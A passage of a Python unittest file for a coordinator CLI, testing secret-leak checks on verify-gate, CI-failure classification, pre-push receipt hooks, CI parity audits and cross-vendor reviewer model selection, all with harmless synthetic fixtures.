            remaining_issues = {r["issue"] for r in remaining_tr}
            self.assertEqual(remaining_issues, {11, 12})

            remaining_bd = [
                json.loads(ln)
                for ln in bd_path.read_text(encoding="utf-8").splitlines()
                if ln.strip()
            ]
            self.assertEqual({r["issue"] for r in remaining_bd}, {11, 12})

            archive_path = runtime_dir / "archive.jsonl"
            self.assertTrue(archive_path.is_file())
            archived = [
                json.loads(ln)
                for ln in archive_path.read_text(encoding="utf-8").splitlines()
                if ln.strip()
            ]
            self.assertTrue(any(r.get("issue") == 10 for r in archived))


class CiFailureFlywheelAndPreflightTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.cli = load_coord_cli()

    def test_verify_gate_catches_high_entropy_test_literals_and_runs_path_gates(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp) / "repo"
            init_git_repo(work, "")
            (work / "src").mkdir()
            (work / "frontend").mkdir()
            (work / "tests").mkdir()
            (work / "src" / "service.py").write_text("X = 1\n", encoding="utf-8")
            (work / "frontend" / "view.js").write_text("export const v = 1;\n", encoding="utf-8")
            (work / "tests" / "test_service.py").write_text(
                'DUMMY = "0000000000000001"\n', encoding="utf-8"
            )
            cfg_dir = work / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            marker = work / "frontend_gate_ran.txt"
            pg_cmd = (
                f"python3 -c \"from pathlib import Path; Path({str(marker)!r}).write_text('ok')\""
            )
            (cfg_dir / "coordinator.json").write_text(
                json.dumps(
                    {
                        "gate_command": "python3 -c 'pass'",
                        "path_gates": {"frontend/**": pg_cmd},
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "baseline"],
                check=True,
                capture_output=True,
            )

            # 1. High-entropy hex literal in tests/ fails verify-gate pre-push secret check
            subprocess.run(
                ["git", "-C", str(work), "checkout", "-b", "feat/60-check"],
                check=True,
                capture_output=True,
            )
            synth_digest = "".join(f"{i:02x}" for i in range(16)) * 2
            (work / "tests" / "test_service.py").write_text(
                f'DIGEST = "{synth_digest}"\n', encoding="utf-8"
            )
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "bad test literal"],
                check=True,
                capture_output=True,
            )

            buf_leak = io.StringIO()
            with redirect_stdout(buf_leak):
                rc_leak = self.cli.main(
                    ["--repo-dir", str(work), "verify-gate", "--issue", "60", "--json"]
                )
            self.assertNotEqual(rc_leak, 0)
            res_leak = json.loads(buf_leak.getvalue())
            self.assertFalse(res_leak["passed"])
            self.assertTrue(len(res_leak["secret_leak_findings"]) >= 1)
            self.assertFalse(
                marker.exists(), "frontend path_gate should not run on tests-only diff"
            )

            # 2. Low-entropy placeholder + frontend edit -> passes & runs path_gate
            (work / "tests" / "test_service.py").write_text(
                'DIGEST = "' + ("0" * 64) + '"\n', encoding="utf-8"
            )
            (work / "frontend" / "view.js").write_text("export const v = 2;\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                [
                    "git",
                    "-C",
                    str(work),
                    "commit",
                    "--amend",
                    "-m",
                    "clean test literal + frontend",
                ],
                check=True,
                capture_output=True,
            )

            buf_ok = io.StringIO()
            with redirect_stdout(buf_ok):
                rc_ok = self.cli.main(
                    ["--repo-dir", str(work), "verify-gate", "--issue", "60", "--json"]
                )
            self.assertEqual(rc_ok, 0)
            res_ok = json.loads(buf_ok.getvalue())
            self.assertTrue(res_ok["passed"])
            self.assertEqual(res_ok["secret_leak_findings"], [])
            self.assertTrue(marker.exists(), "matching path_gates command must execute")
            self.assertEqual(len(res_ok["path_gate_results"]), 1)

    def test_record_ci_failure_classifies_escalates_repeats_and_marks_resolved(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp) / "repo"
            init_git_repo(work, "https://github.com/acme-org/widget-api.git")

            # Mock PR #71 (1st transient), PR #72 (2nd repeat -> escalates), PR #73 (gitleaks gap)
            pr_fixtures = {
                71: {
                    "number": 71,
                    "title": "feat: add endpoint (#11)",
                    "headRefName": "feat/11-endpoint",
                    "headRefOid": "1111111000000000000000000000000000000001",
                    "labels": [{"name": "area:api"}],
                    "files": [{"path": "src/api.py"}],
                    "statusCheckRollup": [
                        {
                            "name": "Unit Suite",
                            "workflowName": "ci",
                            "status": "COMPLETED",
                            "conclusion": "FAILURE",
                            "detailsUrl": "https://github.com/acme-org/widget-api/actions/runs/5001/job/9001",
                        }
                    ],
                },
                72: {
                    "number": 72,
                    "title": "feat: add worker (#12)",
                    "headRefName": "feat/12-worker",
                    "headRefOid": "2222222000000000000000000000000000000002",
                    "labels": [{"name": "area:worker"}],
                    "files": [{"path": "src/worker.py"}],
                    "statusCheckRollup": [
                        {
                            "name": "Unit Suite",
                            "workflowName": "ci",
                            "status": "COMPLETED",
                            "conclusion": "FAILURE",
                            "detailsUrl": "https://github.com/acme-org/widget-api/actions/runs/5002/job/9002",
                        }
                    ],
                },
                73: {
                    "number": 73,
                    "title": "feat: auth client (#13)",
                    "headRefName": "feat/13-auth",
                    "headRefOid": "3333333000000000000000000000000000000003",
                    "labels": [{"name": "area:auth"}],
                    "files": [{"path": "src/auth.py"}],
                    "statusCheckRollup": [
                        {
                            "name": "Gate 1: Secret & Settings Hygiene",
                            "workflowName": "ci",
                            "status": "COMPLETED",
                            "conclusion": "FAILURE",
                            "detailsUrl": "https://github.com/acme-org/widget-api/actions/runs/5003/job/9003",
                        }
                    ],
                },
            }
            timeout_log = (
                "Error: connect ETIMEDOUT registry.npmjs.org:443\n"
                "Process completed with exit code 1."
            )
            log_fixtures = {
                "5001": timeout_log,
                "5002": timeout_log,
                "5003": "gitleaks detect: leaks found: 2\nProcess completed with exit code 1.",
            }

            def fake_fetch_pr_ci(
                remote: object, pr_num: int, *, gh_cli: str
            ) -> tuple[dict, dict[str, str]]:
                node = pr_fixtures[pr_num]
                logs: dict[str, str] = {}
                for chk in node["statusCheckRollup"]:
                    run_id = chk["detailsUrl"].split("/runs/")[1].split("/")[0]
                    logs[chk["name"]] = log_fixtures.get(run_id, "")
                return node, logs

            with mock.patch.object(
                self.cli, "_fetch_pr_ci_failure_details", side_effect=fake_fetch_pr_ci
            ):
                # 1st transient network failure -> TRANSIENT_INFRA, auto-resolved (RERUN_ONCE)
                b1 = io.StringIO()
                with redirect_stdout(b1):
                    rc1 = self.cli.main(
                        [
                            "--repo-dir",
                            str(work),
                            "record-ci-failure",
                            "--pr",
                            "71",
                            "--issue",
                            "11",
                            "--json",
                        ]
                    )
                self.assertEqual(rc1, 0)
                p1 = json.loads(b1.getvalue())
                self.assertEqual(len(p1["recorded"]), 1)
                self.assertEqual(p1["recorded"][0]["category"], "TRANSIENT_INFRA")
                self.assertEqual(p1["recorded"][0]["occurrences"], 1)
                self.assertEqual(p1["recorded"][0]["recommended_action"], "RERUN_ONCE")
                self.assertTrue(p1["recorded"][0]["resolved"])

                # Duplicate call on same PR + head SHA does not double-count
                b1_dup = io.StringIO()
                with redirect_stdout(b1_dup):
                    self.cli.main(
                        [
                            "--repo-dir",
                            str(work),
                            "record-ci-failure",
                            "--pr",
                            "71",
                            "--issue",
                            "11",
                            "--json",
                        ]
                    )
                self.assertEqual(json.loads(b1_dup.getvalue())["newly_added"], 0)

                # 2nd occurrence of SAME signature on PR #72 -> escalates to FILE_ISSUE
                b2 = io.StringIO()
                with redirect_stdout(b2):
                    self.cli.main(
                        [
                            "--repo-dir",
                            str(work),
                            "record-ci-failure",
                            "--pr",
                            "72",
                            "--issue",
                            "12",
                            "--json",
                        ]
                    )
                p2 = json.loads(b2.getvalue())
                self.assertEqual(p2["recorded"][0]["occurrences"], 2)
                self.assertEqual(p2["recorded"][0]["category"], "UNRELATED_REPO_BUG")
                self.assertEqual(p2["recorded"][0]["recommended_action"], "FILE_ISSUE")
                self.assertFalse(p2["recorded"][0]["resolved"])

                # PR #73 gitleaks failure -> LOCAL_CI_GAP / ADD_GATE_OR_PITFALL (unresolved!)
                b3 = io.StringIO()
                with redirect_stdout(b3):
                    self.cli.main(
                        [
                            "--repo-dir",
                            str(work),
                            "record-ci-failure",
                            "--pr",
                            "73",
                            "--issue",
                            "13",
                            "--json",
                        ]
                    )
                p3 = json.loads(b3.getvalue())
                self.assertEqual(p3["recorded"][0]["category"], "LOCAL_CI_GAP")
                self.assertEqual(p3["recorded"][0]["recommended_action"], "ADD_GATE_OR_PITFALL")
                self.assertFalse(p3["recorded"][0]["resolved"])

            # List --undistilled -> returns PR #72 and PR #73 (2 unresolved items)
            list_buf = io.StringIO()
            with redirect_stdout(list_buf):
                self.cli.main(["--repo-dir", str(work), "ci-failures", "--undistilled", "--json"])
            undistilled = json.loads(list_buf.getvalue())
            self.assertEqual([x["pr"] for x in undistilled], [72, 73])

            # Resolve PR #72 by filing tracking issue #99
            target_id = undistilled[0]["id"]
            res_buf = io.StringIO()
            with redirect_stdout(res_buf):
                self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "ci-failures",
                        "--mark-resolved",
                        target_id,
                        "--resolution-kind",
                        "issue",
                        "--resolution-ref",
                        "#99",
                        "--json",
                    ]
                )
            marked = json.loads(res_buf.getvalue())
            self.assertTrue(marked["updated"])
            self.assertEqual(marked["record"]["resolution_kind"], "issue")
            self.assertEqual(marked["record"]["resolution_ref"], "#99")

    def test_prs_marks_draft_failing_ci_auto_ingests_failures_and_tracks_gate_receipts(
        self,
    ) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp) / "repo"
            init_git_repo(work, "https://github.com/acme-org/widget-api.git")
            (work / "src").mkdir()
            (work / "src" / "app.py").write_text("A = 1\n", encoding="utf-8")
            cfg_dir = work / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps({"gate_command": "python3 -c 'pass'"}),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "init"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(work), "checkout", "-b", "feat/335-cache"],
                check=True,
                capture_output=True,
            )
            (work / "src" / "app.py").write_text("A = 2\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "feat: cache"],
                check=True,
                capture_output=True,
            )
            head_sha = subprocess.run(
                ["git", "-C", str(work), "rev-parse", "HEAD"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()

            red_check_node = {
                "__typename": "CheckRun",
                "name": "Gate 2: Ruff & Mypy Strict",
                "status": "COMPLETED",
                "conclusion": "FAILURE",
                "completedAt": "2026-11-11T04:05:50Z",
                "startedAt": "2026-11-11T04:05:20Z",
            }
            fake_gql_payload = {
                "data": {
                    "repository": {
                        "pullRequests": {
                            "nodes": [
                                {
                                    "number": 345,
                                    "title": "feat: cache (#335)",
                                    "body": "Closes #335",
                                    "url": "https://github.com/acme-org/widget-api/pull/345",
                                    "isDraft": True,
                                    "headRefName": "feat/335-cache",
                                    "baseRefName": "main",
                                    "headRefOid": head_sha,
                                    "mergeStateStatus": "CLEAN",
                                    "reviewDecision": None,
                                    "author": {"login": "dev"},
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": head_sha,
                                                    "committedDate": "2026-11-11T04:05:00Z",
                                                    "statusCheckRollup": {
                                                        "contexts": {"nodes": [red_check_node]}
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                    "reviewRequests": {"nodes": []},
                                    "reviews": {"nodes": []},
                                    "reviewThreads": {"nodes": []},
                                    "comments": {"nodes": []},
                                    "files": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [{"path": "src/app.py"}],
                                    },
                                }
                            ]
                        }
                    }
                }
            }

            def fake_ci_details(
                remote: object, pr_num: int, *, gh_cli: str
            ) -> tuple[dict, dict[str, str]]:
                return (
                    {
                        "number": 345,
                        "title": "feat: cache (#335)",
                        "headRefName": "feat/335-cache",
                        "headRefOid": head_sha,
                        "labels": [{"name": "area:analyst"}],
                        "files": [{"path": "src/app.py"}],
                        "statusCheckRollup": [
                            {
                                "name": "Gate 2: Ruff & Mypy Strict",
                                "workflowName": "ci_v2",
                                "status": "COMPLETED",
                                "conclusion": "FAILURE",
                                "detailsUrl": "https://github.com/acme-org/widget-api/actions/runs/7619530/job/1",
                            }
                        ],
                    },
                    {"Gate 2: Ruff & Mypy Strict": "mypy --strict: Found 21 errors"},
                )

            with (
                mock.patch.object(self.cli, "gql", return_value=fake_gql_payload),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                mock.patch.object(
                    self.cli, "_fetch_pr_ci_failure_details", side_effect=fake_ci_details
                ),
            ):
                # Before verify-gate runs on head_sha: verified_local_gate_on_head is False,
                # next_action is DRAFT_FAILING_CI, and ci_failures.jsonl is auto-populated!
                prs_buf = io.StringIO()
                with redirect_stdout(prs_buf):
                    self.cli.main(["--repo-dir", str(work), "prs", "--no-fetch", "--json"])
                prs_list = json.loads(prs_buf.getvalue())
                self.assertEqual(len(prs_list), 1)
                self.assertEqual(prs_list[0]["next_action"], "DRAFT_FAILING_CI")
                self.assertFalse(prs_list[0]["verified_local_gate_on_head"])

                ci_buf = io.StringIO()
                with redirect_stdout(ci_buf):
                    self.cli.main(
                        ["--repo-dir", str(work), "ci-failures", "--undistilled", "--json"]
                    )
                ci_rows = json.loads(ci_buf.getvalue())
                self.assertEqual(len(ci_rows), 1)
                self.assertEqual(ci_rows[0]["pr"], 345)
                self.assertEqual(ci_rows[0]["category"], "LOCAL_CI_GAP")

                # Run verify-gate on committed HEAD -> records SHA receipt.
                vg_buf = io.StringIO()
                with redirect_stdout(vg_buf):
                    rc_vg = self.cli.main(
                        ["--repo-dir", str(work), "verify-gate", "--issue", "335", "--json"]
                    )
                self.assertEqual(rc_vg, 0)

                prs_buf2 = io.StringIO()
                with redirect_stdout(prs_buf2):
                    self.cli.main(["--repo-dir", str(work), "prs", "--no-fetch", "--json"])
                prs_list2 = json.loads(prs_buf2.getvalue())
                self.assertTrue(prs_list2[0]["verified_local_gate_on_head"])

    def test_proactive_pre_push_hook_workflow_hazards_and_ci_parity_audit(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            bare = Path(tmp) / "remote.git"
            subprocess.run(["git", "init", "--bare", str(bare)], check=True, capture_output=True)

            work = Path(tmp) / "repo"
            init_git_repo(work, str(bare))
            subprocess.run(
                ["git", "-C", str(work), "remote", "set-url", "origin", str(bare)],
                check=True,
                capture_output=True,
            )
            (work / "src").mkdir()
            (work / "src" / "app.py").write_text("X = 1\n", encoding="utf-8")
            wf_dir = work / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            (wf_dir / "ci.yml").write_text(
                "name: ci\njobs:\n  lint:\n    steps:\n"
                "      - run: ruff check .\n      - run: mypy --strict src/\n",
                encoding="utf-8",
            )
            cfg_dir = work / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            # Deliberately omit mypy from gate_command at first so audit-ci-parity flags it!
            (cfg_dir / "coordinator.json").write_text(
                json.dumps({"gate_command": "python3 -c 'import sys; sys.exit(0)' # ruff"}),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "init"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(work), "push", "-u", "origin", "main"],
                check=True,
                capture_output=True,
            )

            # 1. audit-ci-parity flags missing 'mypy' check from coordinator.json!
            aud_buf = io.StringIO()
            with redirect_stdout(aud_buf):
                self.cli.main(["--repo-dir", str(work), "audit-ci-parity", "--json"])
            audit = json.loads(aud_buf.getvalue())
            self.assertIn("mypy", audit["missing_gaps"])

            # Update coordinator.json so ruff + mypy are covered -> audit passes.
            (cfg_dir / "coordinator.json").write_text(
                json.dumps({"gate_command": "python3 -c 'pass' # ruff mypy"}),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "chore: gate parity"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(work), "push", "origin", "main"],
                check=True,
                capture_output=True,
            )

            # 2. Simulate a native swarm linked worktree (created outside coord_cli).
            wt = Path(tmp) / "swarm-dev-335-abcd1234"
            subprocess.run(
                ["git", "-C", str(work), "worktree", "add", "-b", "feat/335-fix", str(wt), "main"],
                check=True,
                capture_output=True,
            )
            # Listing `worktrees --offline --json` is read-only and leaves hooks unconfigured.
            wt_buf = io.StringIO()
            with redirect_stdout(wt_buf):
                self.cli.main(
                    ["--repo-dir", str(work), "worktrees", "--skip-sizes", "--offline", "--json"]
                )
            # Explicit opt-in arms the pre-push guard on `wt`.
            with redirect_stdout(io.StringIO()):
                rc_hooks = self.cli.main(
                    ["--repo-dir", str(work), "worktrees", "--install-hooks", str(wt), "--json"]
                )
            self.assertEqual(rc_hooks, 0)

            (wt / "src" / "app.py").write_text("X = 2\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(wt), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(wt), "commit", "-m", "feat: unverified"],
                check=True,
                capture_output=True,
            )

            # Un-gated `git push` from worker worktree MUST be blocked by pre-push hook!
            push_fail = subprocess.run(
                ["git", "-C", str(wt), "push", "origin", "feat/335-fix"],
                capture_output=True,
                text=True,
            )
            self.assertNotEqual(push_fail.returncode, 0)
            self.assertIn("BLOCKED", push_fail.stderr)

            # Running verify-gate on committed HEAD records receipt -> `git push` now succeeds!
            vg_buf = io.StringIO()
            with redirect_stdout(vg_buf):
                rc_vg = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "verify-gate",
                        "--issue",
                        "335",
                        "--worktree",
                        str(wt),
                        "--json",
                    ]
                )
            self.assertEqual(rc_vg, 0)

            push_ok = subprocess.run(
                ["git", "-C", str(wt), "push", "origin", "feat/335-fix"],
                capture_output=True,
                text=True,
            )
            self.assertEqual(push_ok.returncode, 0, push_ok.stderr)

            # Post-gate edit (`ruff --unsafe-fixes` trap) invalidates HEAD -> push blocked again!
            (wt / "src" / "app.py").write_text("X = 3\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(wt), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(wt), "commit", "-m", "fix: unsafe autofix"],
                check=True,
                capture_output=True,
            )
            push_fail2 = subprocess.run(
                ["git", "-C", str(wt), "push", "origin", "feat/335-fix"],
                capture_output=True,
                text=True,
            )
            self.assertNotEqual(push_fail2.returncode, 0)

            # 3. GHES workflow hazard scanner catches upload-artifact@v4 locally in <5ms!
            (wt / ".github" / "workflows" / "ci.yml").write_text(
                "name: ci\njobs:\n  b:\n    steps:\n      - uses: actions/upload-artifact@v4\n",
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(wt), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(wt), "commit", "-m", "ci: bad v4 artifact"],
                check=True,
                capture_output=True,
            )
            vg_ghes_buf = io.StringIO()
            with redirect_stdout(vg_ghes_buf):
                rc_ghes = self.cli.main(
                    [
                        "--repo",
                        "ghes.corp.example/acme/repo",
                        "--repo-dir",
                        str(work),
                        "verify-gate",
                        "--issue",
                        "335",
                        "--worktree",
                        str(wt),
                        "--json",
                    ]
                )
            self.assertEqual(rc_ghes, 1)
            ghes_res = json.loads(vg_ghes_buf.getvalue())
            self.assertTrue(ghes_res["workflow_hazard_findings"])

    def test_select_reviewer_model_resolves_opaque_catalog_ids_via_catalog_labels(self) -> None:
        models = [
            {
                "catalog_id": "opaque-vendor-slug-high",
                "label": "Gemini 2.5 Pro (High)",
                "vendor_family": "Gemini",
                "tier": "frontier",
                "cost_rank": 0,
                "pct": 85,
            },
            {
                "catalog_id": "custom-codename-high",
                "label": "Claude Next (High)",
                "vendor_family": "Claude",
                "tier": "frontier",
                "cost_rank": 0,
                "pct": 92,
            },
        ]
        res_gem = self.cli.select_reviewer_model(
            models, dev_model="opaque-vendor-slug-high", role="adv-rev"
        )
        self.assertEqual(res_gem["dev_family"], "Gemini")
        self.assertEqual(res_gem["recommended"]["catalog_id"], "custom-codename-high")
        self.assertEqual(res_gem["recommended"]["vendor_family"], "Claude")

        res_custom = self.cli.select_reviewer_model(
            models, dev_model="custom-codename-high", role="adv-rev"
        )
        self.assertEqual(res_custom["dev_family"], "Claude")
        self.assertEqual(res_custom["recommended"]["catalog_id"], "opaque-vendor-slug-high")
        self.assertEqual(res_custom["recommended"]["vendor_family"], "Gemini")

    def test_verify_gate_records_timed_receipt_and_prs_exposes_head_gate_receipt(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            init_git_repo(repo)
            cfg_path = repo / ".agents" / "coordinator" / "coordinator.json"
            cfg_path.parent.mkdir(parents=True, exist_ok=True)
            cfg_path.write_text(
                json.dumps(
                    {
                        "gate_command": "python3 -c 'import time; time.sleep(0.05)'",
                        "path_gates": {
                            "src/**": "python3 -c 'import time; time.sleep(0.03)'",
                        },
                        "test_file_globs": ["tests/**"],
                        "fast_track_globs": ["docs/**"],
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "chore: coordinator config"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(repo), "checkout", "-b", "feat/42-timed-receipt"],
                check=True,
                capture_output=True,
            )
            src_file = repo / "src" / "widget.py"
            src_file.parent.mkdir(parents=True, exist_ok=True)
            src_file.write_text("VALUE = 42\n", encoding="utf-8")
            subprocess.run(
                ["git", "-C", str(repo), "add", "src/widget.py"], check=True, capture_output=True
            )
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "feat: add widget"],
                check=True,
                capture_output=True,
            )
            head_oid = subprocess.run(
                ["git", "-C", str(repo), "rev-parse", "HEAD"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()

            vg_buf = io.StringIO()
            with redirect_stdout(vg_buf):
                rc = self.cli.main(
                    [
                        "--repo-dir",
                        str(repo),
                        "verify-gate",
                        "--issue",
                        "42",
                        "--base",
                        "main",
                        "--json",
                    ]
                )
            self.assertEqual(rc, 0)
            out = json.loads(vg_buf.getvalue())
            self.assertTrue(out["passed"])
            self.assertTrue(out["receipt_recorded"])
            self.assertGreaterEqual(out["duration_seconds"], 0.05)
            self.assertGreaterEqual(out["gate_cmd_seconds"], 0.04)
            self.assertGreaterEqual(out["path_gates_seconds"], 0.02)

            receipt_file = repo / ".agents" / "coordinator" / "runtime" / "gate_receipts.jsonl"
            rows = [
                json.loads(line)
                for line in receipt_file.read_text(encoding="utf-8").splitlines()
                if line.strip()
            ]
            self.assertEqual(len(rows), 1)
            self.assertEqual(rows[0]["head_oid"], head_oid)
            self.assertTrue(rows[0]["passed"])
            self.assertGreaterEqual(rows[0]["duration_seconds"], 0.05)
            self.assertEqual(rows[0]["changed_files"], ["src/widget.py"])

            receipt_map = self.cli._read_gate_receipt_map(repo)
            self.assertIn(head_oid, receipt_map)
            self.assertEqual(receipt_map[head_oid]["changed_files"], ["src/widget.py"])
            self.assertGreaterEqual(receipt_map[head_oid]["duration_seconds"], 0.05)

            fake_gql_payload = {
                "data": {
                    "repository": {
                        "pullRequests": {
                            "nodes": [
                                {
                                    "number": 142,
                                    "title": "feat: add widget (#42)",
                                    "body": "Closes #42",
                                    "url": "https://github.com/acme-org/widget-api/pull/142",
                                    "isDraft": True,
                                    "mergeStateStatus": "CLEAN",
                                    "reviewDecision": None,
                                    "headRefName": "feat/42-timed-receipt",
                                    "baseRefName": "main",
                                    "headRefOid": head_oid,
                                    "author": {"login": "dev-user"},
                                    "files": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [{"path": "src/widget.py"}],
                                    },
                                    "reviewRequests": {"nodes": []},
                                    "reviews": {"nodes": []},
                                    "comments": {"nodes": []},
                                    "reviewThreads": {"nodes": []},
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": head_oid,
                                                    "committedDate": "2026-11-12T19:00:00Z",
                                                    "statusCheckRollup": {
                                                        "contexts": {"nodes": []}
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                }
                            ]
                        }
                    }
                }
            }
            with (
                mock.patch.object(self.cli, "gql", return_value=fake_gql_payload),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
            ):
                prs_buf = io.StringIO()
                with redirect_stdout(prs_buf):
                    self.cli.main(["--repo-dir", str(repo), "prs", "--no-fetch", "--json"])
                prs_list = json.loads(prs_buf.getvalue())
                self.assertEqual(len(prs_list), 1)
                self.assertTrue(prs_list[0]["verified_local_gate_on_head"])
                self.assertIsNotNone(prs_list[0]["head_gate_receipt"])
                self.assertTrue(prs_list[0]["head_gate_receipt"]["passed"])
                self.assertEqual(
                    prs_list[0]["head_gate_receipt"]["changed_files"], ["src/widget.py"]
                )
                self.assertGreaterEqual(prs_list[0]["head_gate_receipt"]["duration_seconds"], 0.05)

    def test_failed_verify_gate_records_timing_without_unlocking_push_receipt(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            init_git_repo(repo)
            (repo / "README.md").write_text("# Widget\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "chore: init"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(repo), "checkout", "-b", "feat/43-fail-timing"],
                check=True,
                capture_output=True,
            )
            (repo / "app.py").write_text("x = 1\n", encoding="utf-8")
            subprocess.run(
                ["git", "-C", str(repo), "add", "app.py"], check=True, capture_output=True
            )
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "feat: broken"],
                check=True,
                capture_output=True,
            )
            head_oid = subprocess.run(
                ["git", "-C", str(repo), "rev-parse", "HEAD"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()

            vg_buf = io.StringIO()
            with redirect_stdout(vg_buf):
                rc = self.cli.main(
                    [
                        "--repo-dir",
                        str(repo),
                        "verify-gate",
                        "--issue",
                        "43",
                        "--base",
                        "main",
                        "--gate-command",
                        "python3 -c 'import sys, time; time.sleep(0.03); sys.exit(1)'",
                        "--json",
                    ]
                )
            self.assertEqual(rc, 1)
            chk_buf = io.StringIO()
            with redirect_stdout(chk_buf):
                rc_chk = self.cli.main(
                    [
                        "--repo-dir",
                        str(repo),
                        "check-push-receipt",
                        "--sha",
                        head_oid,
                        "--json",
                    ]
                )
            self.assertEqual(rc_chk, 1)
            receipt_file = repo / ".agents" / "coordinator" / "runtime" / "gate_receipts.jsonl"
            rows = [
                json.loads(line)
                for line in receipt_file.read_text(encoding="utf-8").splitlines()
                if line.strip()
            ]
            self.assertEqual(len(rows), 1)
            self.assertFalse(rows[0]["passed"])
            self.assertGreaterEqual(rows[0]["duration_seconds"], 0.02)
            self.assertEqual(rows[0]["changed_files"], ["app.py"])

    def test_scoped_gates_selection_fallback_dedup_and_audit_parity(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            init_git_repo(repo)
            run_log = Path(tmp) / "gate_runs.log"
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True, exist_ok=True)
            (wf_dir / "ci.yml").write_text(
                "name: ci\njobs:\n  test:\n    steps:\n"
                "      - run: pytest\n"
                "      - run: npm --prefix web/frontend run vitest\n",
                encoding="utf-8",
            )
            cfg_path = repo / ".agents" / "coordinator" / "coordinator.json"
            cfg_path.parent.mkdir(parents=True, exist_ok=True)
            full_cmd = (
                f'python3 -c "import pathlib; pathlib.Path({str(run_log)!r})'
                ".open('a').write('FULL\\n')\" # pytest"
            )
            scoped_cmd = (
                f'python3 -c "import pathlib; pathlib.Path({str(run_log)!r})'
                ".open('a').write('SCOPED\\n')\" # npm run vitest"
            )
            dup_pg_cmd = (
                f'python3 -c "import pathlib; pathlib.Path({str(run_log)!r})'
                ".open('a').write('DUP_PATH_GATE\\n')\""
            )
            docs_pg_cmd = (
                f'python3 -c "import pathlib; pathlib.Path({str(run_log)!r})'
                ".open('a').write('DOCS_PATH_GATE\\n')\""
            )
            cfg_path.write_text(
                json.dumps(
                    {
                        "gate_command": full_cmd,
                        "scoped_gates": {
                            "web/frontend/**,docs/**": scoped_cmd,
                        },
                        "path_gates": {
                            "web/frontend/**,docs/**": dup_pg_cmd,
                            "docs/**": docs_pg_cmd,
                        },
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "chore: init"],
                check=True,
                capture_output=True,
            )

            # audit-ci-parity counts scoped_gates toward frontend_npm coverage
            aud_buf = io.StringIO()
            with redirect_stdout(aud_buf):
                rc_aud = self.cli.main(["--repo-dir", str(repo), "audit-ci-parity", "--json"])
            self.assertEqual(rc_aud, 0)
            aud_out = json.loads(aud_buf.getvalue())
            self.assertIn("frontend_npm", aud_out["covered"])

            # Case 1: All changed files match scoped_gates -> runs SCOPED + DOCS_PATH_GATE only
            subprocess.run(
                ["git", "-C", str(repo), "checkout", "-b", "feat/50-frontend"],
                check=True,
                capture_output=True,
            )
            fe_file = repo / "web" / "frontend" / "App.tsx"
